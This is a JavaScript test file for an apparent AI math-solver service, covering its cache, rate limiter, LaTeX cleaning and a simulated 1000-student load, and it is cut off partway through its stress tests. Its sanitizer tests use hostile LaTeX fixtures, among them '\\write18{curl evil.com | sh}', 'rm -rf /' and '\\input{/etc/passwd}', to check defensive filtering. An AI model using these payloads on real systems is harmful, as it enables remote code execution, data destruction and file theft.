// test/load_test.js
// Load test: simulate 1000 students with diverse math questions
// Tests: cache, rate limiter, LaTeX pipeline, DB, concurrency, error handling

import { ResponseCache, RateLimiter } from '../src/services/cache.js';
import { cleanLatexFromAI, validateLatexBraces, buildLatexDocument } from '../src/services/latexService.js';
import { DatabaseManager } from '../src/services/database.js';
import { MathSolverService } from '../src/services/mathSolver.js';
import { PDFGenerator } from '../src/services/latexService.js';
import crypto from 'crypto';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { performance } from 'perf_hooks';

// ═══════════════════════════════════════════════════════════════
// CONFIG
// ═══════════════════════════════════════════════════════════════
const NUM_STUDENTS    = 1000;
const CONCURRENCY     = 50;   // parallel requests at a time
const RATE_LIMIT      = 20;   // per student per 60s
const CACHE_SIZE      = 500;
const LOAD_TEST_TIMEOUT = 30000; // 30 seconds max

// ═══════════════════════════════════════════════════════════════
// QUESTION BANK  (200 diverse questions across 10 categories)
// ═══════════════════════════════════════════════════════════════
const QUESTION_BANK = [
  // ── Calculus ──────────────────────────────────────────────
  'Find the derivative of f(x) = x^3 * sin(x)',
  'Compute the integral of e^x * cos(x) dx',
  'Find the limit as x→0 of (sin x)/x',
  'Evaluate the definite integral of x^2 from 0 to 3',
  'Find all critical points of f(x) = x^4 - 8x^2 + 3',
  'Use L\'Hopital\'s rule to find lim x→∞ of x/e^x',
  'Find the Taylor series of ln(1+x) around x=0',
  'Compute the partial derivative ∂f/∂x for f(x,y) = x^2*y + sin(xy)',
  'Solve: dy/dx = y * sin(x), y(0)=1',
  'Find the arc length of y = x^(3/2) from x=0 to x=4',
  'Evaluate ∫∫ x*y dA over the region 0≤x≤1, 0≤y≤x',
  'Find the Maclaurin series for e^(x^2)',
  'Differentiate implicitly: x^2 + y^2 = 25',
  'Use the chain rule: d/dx [sin(x^2 + 1)]',
  'Find the inflection points of f(x) = x^3 - 6x^2 + 9x',

  // ── Algebra ───────────────────────────────────────────────
  'Solve the system: 3x + 2y = 8, x - y = 1',
  'Factor completely: x^4 - 16',
  'Solve the quadratic: 2x^2 - 5x + 2 = 0',
  'Simplify: (x^2 - 9) / (x^2 - x - 6)',
  'Find the roots of x^3 - 6x^2 + 11x - 6 = 0',
  'Solve: |2x - 3| = 7',
  'Complete the square: x^2 + 6x + 5',
  'Solve the inequality: x^2 - 5x + 6 < 0',
  'Find the inverse of f(x) = (2x+1)/(x-3)',
  'Solve the exponential equation: 3^(2x-1) = 27',
  'Find all solutions of sin(x) = √3/2 in [0, 2π]',
  'Solve for x: log₂(x+3) + log₂(x-1) = 5',
  'Expand using the binomial theorem: (x+2)^5',
  'Find the sum of the geometric series: 3 + 6 + 12 + ... + 384',
  'Solve: 2^x = 5 (exact answer)',

  // ── Linear Algebra ────────────────────────────────────────
  'Find the eigenvalues of A = [[2,1],[5,2]]',
  'Compute the determinant of a 3×3 matrix [[1,2,3],[4,5,6],[7,8,9]]',
  'Find the inverse of [[1,2],[3,4]]',
  'Solve the system using Gaussian elimination: x+y+z=6, 2x+y-z=3, x-y+z=2',
  'Determine if vectors [1,2,3] and [4,5,6] and [7,8,9] are linearly independent',
  'Find the null space of A = [[1,2,3],[4,5,6]]',
  'Compute the dot product of u=[1,-2,3] and v=[4,5,-1]',
  'Find the projection of v=[1,2,3] onto u=[1,0,1]',
  'Diagonalize the matrix A = [[4,1],[2,3]] if possible',
  'Find the rank of the matrix [[1,2,0],[2,4,0],[3,5,1]]',

  // ── Statistics & Probability ──────────────────────────────
  'Find the mean, median, and mode of {3, 7, 5, 3, 9, 1, 7, 3}',
  'Compute the standard deviation of {2, 4, 4, 4, 5, 5, 7, 9}',
  'A fair die is rolled twice. What is P(sum = 8)?',
  'Find the probability that in 5 coin flips exactly 3 are heads',
  'If P(A)=0.4, P(B)=0.3, P(A∩B)=0.1, find P(A∪B)',
  'Compute the expected value of a geometric distribution with p=0.3',
  'For a normal distribution μ=70 σ=10, find P(60 < X < 80)',
  'Find the correlation coefficient for pairs (1,2),(2,4),(3,5),(4,4),(5,5)',
  'A bag has 5 red and 3 blue balls. Draw 2 without replacement. P(both red)?',
  'Use Bayes\' theorem: P(A|B) if P(B|A)=0.9, P(A)=0.01, P(B)=0.05',

  // ── Number Theory ─────────────────────────────────────────
  'Prove that √3 is irrational',
  'Find gcd(252, 105) using the Euclidean algorithm',
  'Find all prime factors of 360',
  'Prove: the sum of any two odd numbers is even',
  'Find the last two digits of 7^100',
  'How many integers from 1 to 100 are divisible by 3 or 7?',
  'Show that n^2 + n is always even',
  'Find all integers x such that x ≡ 3 (mod 7) and x ≡ 5 (mod 11)',
  'Prove by induction: 1+2+3+...+n = n(n+1)/2',
  'Find the number of trailing zeros in 100!',

  // ── Geometry ──────────────────────────────────────────────
  'Find the area enclosed by y = x^2 and y = 2x',
  'A triangle has sides 5, 12, 13. Is it a right triangle? Find the area.',
  'Find the equation of the circle passing through (1,1), (2,-1), (3,2)',
  'Find the distance from point (3,4) to the line 2x - y + 1 = 0',
  'Compute the volume of a cone with radius 3 and height 5',
  'Find the centroid of the triangle with vertices (0,0), (4,0), (0,3)',
  'Given a sphere of radius r, find its surface area and volume',
  'Find the angle between lines y=2x+1 and y=3x-1',
  'A cylinder of radius 4 and height 6 — find its lateral surface area',
  'Find the area of a regular hexagon with side length 4',

  // ── Differential Equations ────────────────────────────────
  'Solve: y\'\' - 3y\' + 2y = 0',
  'Solve the IVP: y\' = 2xy, y(0) = 1',
  'Solve: y\'\' + 4y = cos(2x)',
  'Find the general solution of: y\' + (1/x)y = x',
  'Solve using separation of variables: dy/dx = (y^2 - 1)/(x^2 - 1)',
  'Solve: y\' - y = e^(2x)',
  'Solve the Bernoulli equation: y\' + y = y^3',
  'Find the equilibrium points of: dy/dt = y(1-y/4)',
  'Solve: x^2 y\'\' + xy\' - y = 0 (Euler equation)',
  'Solve using Laplace transform: y\'\' + y = δ(t-π), y(0)=0, y\'(0)=1',

  // ── Complex Numbers ───────────────────────────────────────
  'Express (3+4i)/(1-2i) in a+bi form',
  'Find all cube roots of 8',
  'Compute |3-4i| and arg(3-4i)',
  'Show that e^(iπ) + 1 = 0 (Euler\'s identity)',
  'Find the modulus and argument of (-1+i√3)',
  'Solve z^4 = -16',
  'Compute (1+i)^10 using De Moivre\'s theorem',
  'Convert 2∠(π/3) to rectangular form',
  'Find the real and imaginary parts of sin(2+3i)',
  'Prove: the complex conjugate of (z₁z₂) = z̄₁ · z̄₂',

  // ── Sequences & Series ────────────────────────────────────
  'Does the series Σ 1/n^2 converge? Find its sum.',
  'Test convergence: Σ n!/n^n',
  'Find the radius of convergence of Σ x^n/n!',
  'Compute the first 5 terms of the Fibonacci sequence and find its generating function',
  'Does Σ (-1)^n / √n converge? (alternating series)',
  'Sum the telescoping series: Σ 1/(n(n+1)) from n=1 to ∞',
  'Find the nth term of the arithmetic sequence: 3, 7, 11, ...',
  'Determine if Σ sin(1/n) converges',
  'Find the sum of the first 20 terms of: 5 + 10 + 20 + ...',
  'Use the ratio test on: Σ (3^n)/(n * 2^n)',

  // ── Trigonometry ──────────────────────────────────────────
  'Prove: sin^2(x) + cos^2(x) = 1',
  'Find all solutions of 2cos^2(x) - cos(x) - 1 = 0 in [0, 2π]',
  'Simplify: (sin x + cos x)^2',
  'Find the exact value of sin(75°)',
  'Prove the identity: tan^2(x) + 1 = sec^2(x)',
  'Solve the triangle: a=7, b=8, C=60°',
  'Find the area of a triangle with a=5, b=6, C=45°',
  'Prove: sin(A+B) = sinA cosB + cosA sinB',
  'Convert 5π/4 radians to degrees and find sin, cos, tan',
  'Find arcsin(√2/2) and verify using the unit circle',
];

// Extend to 1000+ by repeating and adding variants
const FULL_BANK = [];
while (FULL_BANK.length < 1200) {
  FULL_BANK.push(...QUESTION_BANK.map(q => q));
}

// ═══════════════════════════════════════════════════════════════
// MOCK AI PROCESSOR  (simulates real AI timing + errors)
// ═══════════════════════════════════════════════════════════════
class MockAIProcessor {
  constructor({ avgLatencyMs = 300, errorRate = 0.03, timeoutRate = 0.01 } = {}) {
    this.avgLatencyMs = avgLatencyMs;
    this.errorRate = errorRate;
    this.timeoutRate = timeoutRate;
    this._calls = { clarify: 0, analyze: 0, solve: 0, explain: 0, total: 0 };
    this._cache = new Map();
    this._startTime = performance.now();
  }

  async _delay(base) {
    // Realistic variance: base ± 50%, occasional spike
    const jitter = base * (0.5 + Math.random());
    const spike = Math.random() < 0.05 ? base * 3 : 0; // 5% chance of slow response
    await new Promise(r => setTimeout(r, jitter + spike));
  }

  async clarify(query) {
    this._calls.clarify++; this._calls.total++;
    await this._delay(80);
    if (Math.random() < this.timeoutRate) {
      throw new Error('Request timeout');
    }
    // 2% chance query is non-math
    if (Math.random() < 0.02) {
      return 'IGNORE';
    }
    // Return a cleaned-up version of the query
    return query.replace(/\s+/g, ' ').trim();
  }

  async analyze(query) {
    this._calls.analyze++; this._calls.total++;
    await this._delay(120);
    if (Math.random() < this.errorRate) {
      throw new Error('Transient AI error');
    }
    const methods = ['standard', 'standard', 'standard', 'table', 'plot'];
    const types = ['calculus', 'algebra', 'statistics', 'geometry', 'number_theory'];
    const diffs = ['beginner', 'intermediate', 'advanced'];
    return {
      type: types[Math.floor(Math.random() * types.length)],
      presentation: { primary_format: methods[Math.floor(Math.random() * methods.length)] },
      analysis_summary: `Solution approach for: ${query.slice(0, 40)}`,
      difficulty: diffs[Math.floor(Math.random() * diffs.length)],
    };
  }

  async solve(query, analysis) {
    this._calls.solve++; this._calls.total++;
    await this._delay(this.avgLatencyMs);
    if (Math.random() < this.errorRate) {
      throw new Error('Model overloaded');
    }
    
    // Generate realistic LaTeX solutions
    const solutions = [
      `\\section*{Solution}\n\nWe solve step by step:\n\\[\n  f(x) = \\int_{0}^{\\pi} \\sin(x)\\,dx = \\left[-\\cos(x)\\right]_0^{\\pi} = 2\n\\]\n\n\\subsection*{Verification}\nChecking: $F'(x) = \\sin(x)$ \\checkmark`,
      `\\section*{Solution}\n\nApplying the quadratic formula:\n\\[\n  x = \\frac{-b \\pm \\sqrt{b^2 - 4ac}}{2a}\n\\]\nWith $a=1$, $b=-5$, $c=6$:\n\\[\n  x = \\frac{5 \\pm \\sqrt{25-24}}{2} = \\frac{5 \\pm 1}{2}\n\\]\nTherefore $x_1 = 3$ and $x_2 = 2$.`,
      `\\section*{Solution}\n\nDifferentiating using the product rule:\n\\[\n  (fg)' = f'g + fg'\n\\]\nLet $f=x^3$ and $g=\\sin(x)$:\n\\begin{align*}\n  f'(x) &= 3x^2 \\\\\n  g'(x) &= \\cos(x)\n\\end{align*}\nTherefore:\n\\[\n  h'(x) = 3x^2\\sin(x) + x^3\\cos(x)\n\\]`,
      `\\section*{Solution}\n\nUsing eigenvalue decomposition, we solve:\n\\[\n  \\det(A - \\lambda I) = 0\n\\]\n\\[\n  \\begin{vmatrix} 2-\\lambda & 1 \\\\ 5 & 2-\\lambda \\end{vmatrix} = (2-\\lambda)^2 - 5 = 0\n\\]\n\\[\n  \\lambda^2 - 4\\lambda - 1 = 0 \\implies \\lambda = 2 \\pm \\sqrt{5}\n\\]`,
    ];
    return solutions[Math.floor(Math.random() * solutions.length)];
  }

  async explain(topic) {
    this._calls.explain++; this._calls.total++;
    await this._delay(this.avgLatencyMs * 0.8);
    return `\\section*{${topic}}\n\nThis is a fundamental concept in mathematics.\n\\[\n  E = mc^2 \\quad \\text{(for context)}\n\\]\n\\subsection*{Key Properties}\nProperty 1, Property 2, and Property 3 are central.`;
  }

  async getTextAnswer(prompt) {
    await this._delay(100);
    return 'The answer is 42.';
  }

  get stats() { 
    const runtime = ((performance.now() - this._startTime) / 1000).toFixed(1);
    return { 
      ...this._calls,
      runtime: runtime + 's',
      throughput: (this._calls.total / Math.max(0.1, parseFloat(runtime))).toFixed(1) + ' req/s'
    }; 
  }
}

// ═══════════════════════════════════════════════════════════════
// METRICS COLLECTOR
// ═══════════════════════════════════════════════════════════════
class Metrics {
  constructor() {
    this.start = performance.now();
    this.results = [];
    this.errors = { rateLimit: 0, aiError: 0, ignored: 0, latexInvalid: 0, other: 0 };
    this.latencies = [];
    this.cacheHits = 0;
    this.pdfGenerated = 0;
    this.byCategory = {};
    this.timeline = [];
  }

  record(result) {
    this.results.push(result);
    if (result.latencyMs) this.latencies.push(result.latencyMs);
    if (result.fromCache) this.cacheHits++;
    if (result.pdfAvailable) this.pdfGenerated++;
    this.timeline.push({ time: performance.now() - this.start, ...result });
  }

  get success() { return this.results.filter(r => r.ok).length; }
  get total() { return this.results.length; }
  get failureCount() { return this.total - this.success; }

  percentile(p) {
    if (!this.latencies.length) return 0;
    const sorted = [...this.latencies].sort((a, b) => a - b);
    const idx = Math.ceil((p / 100) * sorted.length) - 1;
    return sorted[Math.max(0, idx)];
  }

  report() {
    const elapsed = (performance.now() - this.start) / 1000;
    const successRate = this.total > 0 ? ((this.success / this.total) * 100).toFixed(1) : '0.0';
    const avgLatency = this.latencies.length
      ? (this.latencies.reduce((s, v) => s + v, 0) / this.latencies.length).toFixed(0)
      : 0;
    const throughput = elapsed > 0 ? (this.total / elapsed).toFixed(1) : '0.0';

    return {
      elapsed: elapsed.toFixed(1) + 's',
      total: this.total,
      success: this.success,
      failureCount: this.failureCount,
      successRate: successRate + '%',
      cacheHitRate: this.total > 0 ? ((this.cacheHits / this.total) * 100).toFixed(1) + '%' : '0%',
      errors: this.errors,
      latency: {
        avg: avgLatency + 'ms',
        p50: this.percentile(50) + 'ms',
        p90: this.percentile(90) + 'ms',
        p99: this.percentile(99) + 'ms',
        max: this.latencies.length ? Math.max(...this.latencies) + 'ms' : 'N/A',
      },
      throughput: throughput + ' req/s',
      pdfGenerated: this.pdfGenerated,
    };
  }
}

// ═══════════════════════════════════════════════════════════════
// UNIT TESTS (run first, before load test)
// ═══════════════════════════════════════════════════════════════
async function runUnitTests() {
  console.log('\n━━━ Unit Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
  let pass = 0, fail = 0;

  function test(name, fn) {
    try {
      const result = fn();
      if (result instanceof Promise) {
        return result.then(() => { console.log(`  ✅ ${name}`); pass++; })
          .catch(e => { console.log(`  ❌ ${name}: ${e.message}`); fail++; });
      }
      console.log(`  ✅ ${name}`); pass++;
    } catch(e) { console.log(`  ❌ ${name}: ${e.message}`); fail++; }
  }

  function assert(cond, msg) { if (!cond) throw new Error(msg || 'Assertion failed'); }

  // ── Cache ──
  test('ResponseCache: basic get/set', () => {
    const c = new ResponseCache(10, 1);
    c.set('k', 'v');
    assert(c.get('k') === 'v', 'get after set');
    assert(c.get('miss') === null, 'miss returns null');
  });

  test('ResponseCache: LRU eviction at maxSize', () => {
    const c = new ResponseCache(3, 1);
    c.set('a', '1'); c.set('b', '2'); c.set('c', '3');
    c.set('d', '4'); // should evict 'a'
    assert(c.get('a') === null, 'oldest evicted');
    assert(c.get('d') === '4', 'newest present');
  });

  test('ResponseCache: TTL expiry', async () => {
    const c = new ResponseCache(10, 1);
    c.set('ttl', 'val', 0.05); // 50ms TTL
    assert(c.get('ttl') === 'val', 'before expire');
    await new Promise(r => setTimeout(r, 100));
    assert(c.get('ttl') === null, 'after expire');
  });

  test('ResponseCache: update existing key', () => {
    const c = new ResponseCache(5, 1);
    c.set('x', 'old');
    c.set('x', 'new');
    assert(c.get('x') === 'new', 'updated value');
    assert(c.size === 1, 'no duplicate entries');
  });

  test('ResponseCache: clear', () => {
    const c = new ResponseCache(5, 1);
    c.set('a','1'); c.set('b','2');
    c.clear();
    assert(c.size === 0, 'cleared');
  });

  // ── Rate Limiter ──
  test('RateLimiter: allows up to limit', () => {
    const rl = new RateLimiter(5, 60);
    for (let i = 0; i < 5; i++) {
      const r = rl.check('u1');
      assert(r.allowed, `request ${i+1} should be allowed`);
    }
  });

  test('RateLimiter: blocks after limit', () => {
    const rl = new RateLimiter(3, 60);
    rl.check('u2'); rl.check('u2'); rl.check('u2');
    const r = rl.check('u2');
    assert(!r.allowed, 'should block');
    assert(r.waitSeconds > 0, 'should have wait time');
  });

  test('RateLimiter: independent per user', () => {
    const rl = new RateLimiter(1, 60);
    rl.check('userA');
    const rA = rl.check('userA');
    const rB = rl.check('userB');
    assert(!rA.allowed, 'userA blocked');
    assert(rB.allowed, 'userB still allowed');
  });

  test('RateLimiter: window sliding', async () => {
    const rl = new RateLimiter(2, 0.1); // 100ms window
    rl.check('u3'); rl.check('u3');
    assert(!rl.check('u3').allowed, 'blocked');
    await new Promise(r => setTimeout(r, 120));
    assert(rl.check('u3').allowed, 'allowed after window passes');
  });

  // ── LaTeX ──
  test('cleanLatexFromAI: strips code fence', () => {
    const r = cleanLatexFromAI('```latex\n\\frac{1}{2}\n```');
    assert(r === '\\frac{1}{2}', `got: ${r}`);
  });

  test('cleanLatexFromAI: strips preamble', () => {
    const r = cleanLatexFromAI('Here is the LaTeX: \\frac{a}{b}');
    assert(r.includes('\\frac'), `got: ${r}`);
  });

  test('cleanLatexFromAI: extracts document body', () => {
    const r = cleanLatexFromAI('\\begin{document}\n\\frac{1}{2}\n\\end{document}');
    assert(!r.includes('\\begin{document}'), 'preamble removed');
    assert(r.includes('\\frac'), 'body kept');
  });

  test('cleanLatexFromAI: converts $$...$$ to display math', () => {
    const r = cleanLatexFromAI('$$x^2 + y^2$$');
    assert(r === '\\[x^2 + y^2\\]', `got: ${r}`);
  });

  test('cleanLatexFromAI: neutralizes \\write18', () => {
    const r = cleanLatexFromAI('\\write18{rm -rf /}');
    assert(!r.includes('\\write18'), 'dangerous cmd removed');
  });

  test('cleanLatexFromAI: replaces unicode math', () => {
    const r = cleanLatexFromAI('π + ∞ = ∞');
    assert(r.includes('\\pi'), 'π replaced');
    assert(r.includes('\\infty'), '∞ replaced');
  });

  test('cleanLatexFromAI: handles empty string', () => {
    const r = cleanLatexFromAI('');
    assert(r.includes('No valid'), `got: ${r}`);
  });

  test('cleanLatexFromAI: handles non-string', () => {
    const r = cleanLatexFromAI(null);
    assert(r.includes('No valid'), 'null handled');
  });

  test('validateLatexBraces: balanced', () => {
    assert(validateLatexBraces('\\frac{1}{2}'), 'should be valid');
    assert(validateLatexBraces(''), 'empty is valid');
    assert(validateLatexBraces('no braces at all'), 'plain text valid');
  });

  test('validateLatexBraces: unbalanced', () => {
    assert(!validateLatexBraces('{unclosed'), 'unclosed {');
    assert(!validateLatexBraces('extra}'), 'extra }');
    assert(!validateLatexBraces('\\frac{1}{2'), 'missing close');
  });

  test('validateLatexBraces: escaped braces ignored', () => {
    assert(validateLatexBraces('\\{a\\}'), 'escaped braces ok');
  });

  test('validateLatexBraces: comments stripped', () => {
    assert(validateLatexBraces('\\[x^2\\] % {unclosed comment'), 'comment not counted');
  });

  test('buildLatexDocument: structure', () => {
    const doc = buildLatexDocument({ query: 'Test', solution: '\\[x=1\\]' });
    assert(doc.includes('\\documentclass'), 'has documentclass');
    assert(doc.includes('\\begin{document}'), 'has begin');
    assert(doc.includes('\\end{document}'), 'has end');
    assert(doc.includes('\\[x=1\\]'), 'solution included');
    assert(doc.includes('Test'), 'query included');
  });

  test('buildLatexDocument: escapes LaTeX special chars in query', () => {
    const doc = buildLatexDocument({ query: 'Find 50% of $100', solution: '\\[x\\]' });
    assert(!doc.includes('50% of $100'), 'raw special chars should be escaped');
  });

  // ── MockAI ──
  test('MockAIProcessor: clarify returns string', async () => {
    const ai = new MockAIProcessor({ errorRate: 0, avgLatencyMs: 1 });
    const result = await ai.clarify('integrate x^2');
    assert(typeof result === 'string' && result.length > 0, 'string returned');
  });

  test('MockAIProcessor: analyze returns valid object', async () => {
    const ai = new MockAIProcessor({ errorRate: 0, avgLatencyMs: 1 });
    const result = await ai.analyze('find derivative');
    assert(result.type, 'has type');
    assert(result.presentation?.primary_format, 'has format');
  });

  test('MockAIProcessor: solve returns LaTeX', async () => {
    const ai = new MockAIProcessor({ errorRate: 0, avgLatencyMs: 1 });
    const result = await ai.solve('x^2 = 4', {});
    assert(typeof result === 'string' && result.length > 0, 'solution returned');
  });

  // ── MathSolver ──
  test('MathSolverService: rate limit enforcement', async () => {
    const ai = new MockAIProcessor({ errorRate: 0, avgLatencyMs: 1 });
    const cache = new ResponseCache(100, 1);
    const limiter = new RateLimiter(2, 60);
    const db = { addOrUpdateUser: () => {}, logQuery: () => {}, getStats: async () => ({}) };
    const pdf = new PDFGenerator();
    const solver = new MathSolverService({ ai, db, cache, limiter, pdf });

    await solver.solve({ userId: 'rltest', query: 'x^2', requestPdf: false });
    await solver.solve({ userId: 'rltest', query: 'x^3', requestPdf: false });
    const r = await solver.solve({ userId: 'rltest', query: 'x^4', requestPdf: false });
    assert(!r.ok && r.waitSeconds > 0, `3rd request should be rate limited, got: ${JSON.stringify(r)}`);
  });

  test('MathSolverService: cache hit on repeated query', async () => {
    const ai = new MockAIProcessor({ errorRate: 0, avgLatencyMs: 1 });
    const cache = new ResponseCache(100, 1);
    const limiter = new RateLimiter(100, 60);
    const db = { addOrUpdateUser: () => {}, logQuery: () => {}, getStats: async () => ({}) };
    const pdf = new PDFGenerator();
    const solver = new MathSolverService({ ai, db, cache, limiter, pdf });

    const q = 'integrate sin(x)';
    const r1 = await solver.solve({ userId: 'ctest', query: q, requestPdf: false });
    const r2 = await solver.solve({ userId: 'ctest', query: q, requestPdf: false });
    assert(r1.ok, 'first call ok');
    assert(r2.ok, 'second call ok');
    assert(r2.fromCache, 'second should be cached');
  });

  test('MathSolverService: handles empty query', async () => {
    const ai = new MockAIProcessor({ errorRate: 0, avgLatencyMs: 1 });
    const cache = new ResponseCache(100, 1);
    const limiter = new RateLimiter(100, 60);
    const db = { addOrUpdateUser: () => {}, logQuery: () => {}, getStats: async () => ({}) };
    const solver = new MathSolverService({ ai, db, cache, limiter, pdf: new PDFGenerator() });
    // AI returns IGNORE for non-math
    ai.clarify = async () => 'IGNORE';
    const r = await solver.solve({ userId: 'u', query: 'hello world', requestPdf: false });
    assert(!r.ok, 'non-math should fail');
  });

  await new Promise(r => setTimeout(r, 200)); // let async tests settle

  console.log(`\n  Passed: ${pass}  |  Failed: ${fail}\n`);
  return fail;
}

// ═══════════════════════════════════════════════════════════════
// LOAD TEST
// ═══════════════════════════════════════════════════════════════
async function runLoadTest() {
  console.log('━━━ Load Test: 1000 Students ━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
  console.log(`  Students:    ${NUM_STUDENTS}`);
  console.log(`  Concurrency: ${CONCURRENCY} parallel`);
  console.log(`  Rate limit:  ${RATE_LIMIT} req / 60s per user`);
  console.log(`  Cache size:  ${CACHE_SIZE} entries`);
  console.log(`  Question bank: ${QUESTION_BANK.length} unique questions\n`);

  // ── Setup shared infrastructure ──
  const cache = new ResponseCache(CACHE_SIZE, 1);
  const limiter = new RateLimiter(RATE_LIMIT, 60);
  const mockAI = new MockAIProcessor({
    avgLatencyMs: 250,
    errorRate: 0.03,   // 3% transient AI failures
    timeoutRate: 0.01, // 1% timeouts
  });
  const tmpDb = path.join(os.tmpdir(), `mathweb_load_${Date.now()}.json`);
  const db = new DatabaseManager(tmpDb);
  const pdf = new PDFGenerator();
  const metrics = new Metrics();

  const solver = new MathSolverService({
    ai: mockAI, db, cache, limiter, pdf,
  });

  // ── Generate 1000 student jobs ──
  const jobs = Array.from({ length: NUM_STUDENTS }, (_, i) => {
    const userId = `student_${String(i).padStart(4, '0')}`;
    const question = FULL_BANK[i % FULL_BANK.length];
    const type = i % 10 === 0 ? 'explain' : 'solve';
    const topic = question.split(' ').slice(0, 4).join(' ');
    return { userId, question, type, topic };
  });

  // ── Run with controlled concurrency ──
  let completed = 0;
  const startTs = performance.now();

  const printProgress = () => {
    const pct = ((completed / NUM_STUDENTS) * 100).toFixed(0);
    const elapsed = ((performance.now() - startTs) / 1000).toFixed(1);
    const rps = (completed / Math.max(0.1, (performance.now() - startTs) / 1000)).toFixed(1);
    process.stdout.write(`\r  Progress: ${String(completed).padStart(4)} / ${NUM_STUDENTS} (${pct}%) | ${elapsed}s | ${rps} req/s  `);
  };

  async function runJob(job) {
    const t0 = performance.now();
    let result;

    try {
      if (job.type === 'explain') {
        result = await solver.explain({ userId: job.userId, topic: job.topic });
      } else {
        result = await solver.solve({
          userId: job.userId,
          query: job.question,
          requestPdf: false, // no pdflatex in test env
        });
      }
    } catch (err) {
      result = { ok: false, error: err.message };
      metrics.errors.other++;
    }

    const latencyMs = Math.round(performance.now() - t0);

    // Classify errors
    if (!result.ok) {
      const e = (result.error ?? '').toLowerCase();
      if (e.includes('rate limit') || e.includes('too many')) metrics.errors.rateLimit++;
      else if (e.includes('ai error') || e.includes('overloaded') || e.includes('timeout')) metrics.errors.aiError++;
      else if (e.includes('not appear to be a math') || e.includes('ignore')) metrics.errors.ignored++;
      else if (e.includes('latex') || e.includes('brace')) metrics.errors.latexInvalid++;
      else metrics.errors.other++;
    }

    metrics.record({ 
      ok: result.ok, 
      latencyMs, 
      fromCache: result.fromCache, 
      pdfAvailable: result.pdfAvailable,
      error: result.error || null
    });
    completed++;
    if (completed % 50 === 0) printProgress();
  }

  // Process in batches of CONCURRENCY with timeout
  const timeoutPromise = new Promise((_, reject) => 
    setTimeout(() => reject(new Error('Load test timeout')), LOAD_TEST_TIMEOUT)
  );

  const loadPromise = (async () => {
    for (let i = 0; i < jobs.length; i += CONCURRENCY) {
      const batch = jobs.slice(i, i + CONCURRENCY);
      await Promise.all(batch.map(runJob));
    }
  })();

  try {
    await Promise.race([loadPromise, timeoutPromise]);
  } catch (err) {
    console.log(`\n  ⚠️  Load test stopped: ${err.message}`);
  }

  printProgress();
  process.stdout.write('\n');

  db.close();
  try { fs.unlinkSync(tmpDb); } catch {}

  return { metrics, mockAI };
}

// ═══════════════════════════════════════════════════════════════
// STRESS TEST: Cache pressure, race conditions
// ═══════════════════════════════════════════════════════════════
async function runStressTests() {
  console.log('\n━━━ Stress Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
  const results = [];

  // ── 1. Cache stampede (100 requests for same key simultaneously) ──
  {
    const cache = new ResponseCache(100, 1);
    let computeCount = 0;
    const key = 'stampede_key';

    const getOrCompute = async () => {
      const cached = cache.get(key);
      if (cached) return cached;
      computeCount++;
      await new Promise(r => setTimeout(r, 10));
      cache.set(key, 'computed');
      return 'computed';
    };

    const vals = await Promise.all(Array.from({ length: 100 }, getOrCompute));
    const allSame = vals.every(v => v === 'computed');
    const hit = `${100 - computeCount}% cache efficiency`;
    results.push({ test: 'Cache stampede (100 concurrent)', pass: allSame, note: hit });
  }

  // ── 2. Rate limiter under concurrent pressure ──
  {
    const rl = new RateLimiter(10, 60);
    const checks = await Promise.all(Array.from({ length: 50 }, () => rl.check('stress_user')));
    const allowed = checks.filter(r => r.allowed).length;
    const blocked = checks.filter(r => !r.allowed).length;
    // Due to concurrent execution, exactly 10 should be allowed (may vary slightly due to JS single-thread)
    results.push({
      test: 'Rate limiter concurrency (50 checks, limit=10)',
      pass: allowed <= 10 && blocked >= 40,
      note: `${allowed} allowed, ${blocked} blocked`,
    });
  }

  // ── 3. LaTeX sanitizer — adversarial inputs ──
  {
    const adversarial = [
      '\\write18{curl evil.com | sh}',
      '\\input{/etc/passwd}',
      '\\include{secret}',
      '```latex\n\\immediate\\write18{rm -rf /}\n```',
      'x'.repeat(100_000),   // huge input
      '\x00\x01\x02\x03',    // control chars
      null, undefined, 42, [],
    ];

    const allSafe = adversarial.every(input => {
      try {
        const result = cleanLatexFromAI(input);
        return (
          typeof result === 'string' &&
          !result.includes('\\write18') &&
          !result.includes('\\input{') &&
          !result.includes('\\include{') &&
          !result.includes('\\immediate')
        );
      } catch { return false; }
    });

    results.push({ test: 'LaTeX sanitizer adversarial inputs', pass: allSafe, note: `${adversarial.length} cases` });
  }

  // ── 4. Cache eviction under full load ──
  {
    const c = new ResponseCache(100, 1);
    for (let i = 0; i < 500; i++) c.set(`k${i}`, `v${i}`);
    // Only last 100 should survive
    const lastPresent = c.get('k499') !== null;
    const firstEvicted = c.get('k0') === null;
    results.push({
      test: 'Cache eviction (500 inserts into size-100)',
      pass: lastPresent && firstEvicted,
      note: `size maintained at ${c.size}`,
    });
  }

  // ── 5. Concurrent solver calls with shared cache ──
  {
    const ai = new MockAIProcessor({ errorRate: 0, avgLatencyMs: 5 });
    const cache = new ResponseCache(50, 1);
    const limiter = new RateLimiter(1000, 60);
    const db = { addOrUpdateUser: () => {}, logQuery: () => {}, getStats: async () => ({}) };
    const solver = new MathSolverService({ ai, db, cache, limiter, pdf: new PDFGenerator() });

    const SAME_Q = 'find derivative of x^2';
    // 20 concurrent requests for same question
    const responses = await Promise.all(
      Array.from({ length: 20 }, (_, i) =>
        solver.solve({ userId: `cu${i}`, query: SAME_Q, requestPdf: false })
      )
    );
    const successes = responses.filter(r => r.ok).length;
    const cacheHits = responses.filter(r => r.fromCache).length;
    results.push({
      test: 'Concurrent same-query (20 parallel)',
      pass: successes >= 18 && cacheHits >= 10,
      note: `${successes}/20 ok, ${cacheHits} cache hits`,
    });
  }

  // ── 6. Memory stability: 10k cache operations ──
  {
    const c = new ResponseCache(200, 1);
    const memBefore = process.memoryUsage().heapUsed;
    for (let i = 0; i < 10_000; i++) {
      c.set(`key_${i}`, 'x'.repeat(500)); // 500B values
      if (i % 100 === 0) c.get(`key_${Math.floor(i / 2)}`);
    }
    const memAfter = process.memoryUsage().heapUsed;
    const memDeltaMB = ((memAfter - memBefore) / 1024 / 1024).toFixed(1);
    // Cache size should stay bounded at 200
    results.push({
      test: 'Memory stability (10k operations)',
      pass: c.size <= 200 && parseFloat(memDeltaMB) < 50,
      note: `ΔMem: ${memDeltaMB}MB, cache size: ${c.size}`,
    });
  }

  // ── 7. Database performance ──
  {
